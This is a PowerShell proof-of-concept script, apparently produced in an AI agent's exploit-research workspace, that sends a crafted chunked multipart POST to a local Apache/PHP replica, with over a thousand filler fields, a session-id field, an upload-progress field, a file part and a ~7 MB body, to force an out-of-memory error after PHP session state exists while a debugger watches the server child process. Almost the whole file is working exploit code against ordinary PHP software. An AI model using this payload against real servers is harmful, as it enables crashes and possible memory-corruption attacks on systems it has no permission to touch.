# s3a_prod.ps1 -- late-OOM producer for /cons (8 MiB limit).
# Order: 1001 fillers -> session-id field -> upload-progress -> file -> big.
# FILE_START runs php_session_initialize(); big is then read by
# multipart_buffer_read_body() and OOMs after PS(http_session_vars) exists.
param(
  [string]$Out="s3a",
  [string]$Sid="stagesid0123456789abcdefgh",
  [int]$Fillers=1001,
  [int]$Big=7300000,
  [string]$Path="/cons/trig.php",
  [int]$DbgSecs=30
)
$ErrorActionPreference='SilentlyContinue'
$Root="C:\Users\eq59\Documents\deepseek-harness\default-workspace\t238\replica"
$log="$Root\Apache24\logs\error.log"
$enc=[Text.Encoding]::ASCII
$line=(Select-String -Path "$Root\php\php.ini" -Pattern '^session\.name').Line
$sn=$line.Substring('session.name = '.Length).Trim().Trim('"')
$sp=Join-Path $Root "tmp\sess_$Sid"
[IO.File]::WriteAllBytes($sp,@())
$rst = & pwsh -NoProfile -File .\restart_apache2.ps1 2>&1 | Select-Object -Last 1
Start-Sleep -Milliseconds 700
$m=[regex]::Match($rst,'CHILD=(\d+)'); $child=if($m.Success){[int]$m.Groups[1].Value}else{0}
Write-Output "RESTART $rst"
if(-not $child){ Write-Output 'NOCHILD'; exit 1 }
Remove-Item ".\$Out.dbg.out.txt",".\$Out.dbg.err.txt" -ErrorAction SilentlyContinue
$dp=Start-Process -FilePath "py" -ArgumentList '-3','.\dbg12.py',"$child","$DbgSecs" -RedirectStandardOutput ".\$Out.dbg.out.txt" -RedirectStandardError ".\$Out.dbg.err.txt" -PassThru -WindowStyle Hidden
Start-Sleep -Milliseconds 2200

$b="o_"+([Guid]::NewGuid().ToString("N").Substring(0,8))
$c=New-Object System.Net.Sockets.TcpClient
$c.Connect('127.0.0.1',8080); $c.SendTimeout=900000; $c.ReceiveTimeout=900000
$st=$c.GetStream(); $ms=New-Object IO.MemoryStream; $copy=$st.CopyToAsync($ms)
function Emit([byte[]]$d){
  $hh=$enc.GetBytes(("{0:X}`r`n" -f $d.Length))
  $st.Write($hh,0,$hh.Length); $st.Write($d,0,$d.Length)
  $cr=$enc.GetBytes("`r`n"); $st.Write($cr,0,2); $st.Flush()
}
$hdr=$enc.GetBytes("POST $Path HTTP/1.1`r`nHost: 127.0.0.1`r`nContent-Type: multipart/form-data; boundary=$b`r`nTransfer-Encoding: chunked`r`nConnection: close`r`n`r`n")
$st.Write($hdr,0,$hdr.Length); $st.Flush()
for($i=0;$i -lt $Fillers;$i++){
  $nm="f"+$i.ToString('D4')
  Emit $enc.GetBytes("--$b`r`nContent-Disposition: form-data; name=`"$nm`"`r`n`r`nx`r`n")
}
Emit $enc.GetBytes("--$b`r`nContent-Disposition: form-data; name=`"$sn`"`r`n`r`n$Sid`r`n")
Emit $enc.GetBytes("--$b`r`nContent-Disposition: form-data; name=`"PHP_SESSION_UPLOAD_PROGRESS`"`r`n`r`nprogress`r`n")
Emit $enc.GetBytes("--$b`r`nContent-Disposition: form-data; name=`"z`"; filename=`"z.txt`"`r`nContent-Type: application/octet-stream`r`n`r`nX`r`n")
Emit $enc.GetBytes("--$b`r`nContent-Disposition: form-data; name=`"big`"`r`n`r`n")
$chunk=New-Object byte[] (64*1024); for($k=0;$k -lt $chunk.Length;$k++){$chunk[$k]=0x42}
$left=$Big
while($left -gt 0){ $n=[Math]::Min($left,$chunk.Length); if($n -eq $chunk.Length){ Emit $chunk } else { Emit $chunk[0..($n-1)] }; $left-=$n }
Emit $enc.GetBytes("`r`n--$b--`r`n")
$e=$enc.GetBytes("0`r`n`r`n"); $st.Write($e,0,$e.Length); $st.Flush()
$null=$copy.Wait(900000)
$bytes=$ms.ToArray(); $c.Close()
[IO.File]::WriteAllBytes(".\$Out.resp.bin",$bytes)
Write-Output ("RESP len="+$bytes.Length+" "+( [Text.Encoding]::ASCII.GetString($bytes,0,[Math]::Min(180,$bytes.Length)) -replace "`r`n",' | '))
if($dp){ if(-not $dp.WaitForExit(($DbgSecs+8)*1000)){ Stop-Process -Id $dp.Id -Force } }
Start-Sleep -Milliseconds 300
Write-Output "=== $Out.dbg.out (tail) ==="
if(Test-Path ".\$Out.dbg.out.txt"){ Get-Content ".\$Out.dbg.out.txt" | Select-Object -Last 140 }
if(Test-Path ".\$Out.dbg.err.txt"){ $x=Get-Content ".\$Out.dbg.err.txt" -Raw; if($x){ Write-Output "=== dbg.err ==="; Write-Output $x } }
Write-Output '=== error.log tail ==='
if(Test-Path $log){ Get-Content $log -Tail 10 | ForEach-Object { $_.Substring(0,[Math]::Min(240,$_.Length)) } }
Write-Output "childAlive=$([bool](Get-Process -Id $child -ErrorAction SilentlyContinue)) child=$child"
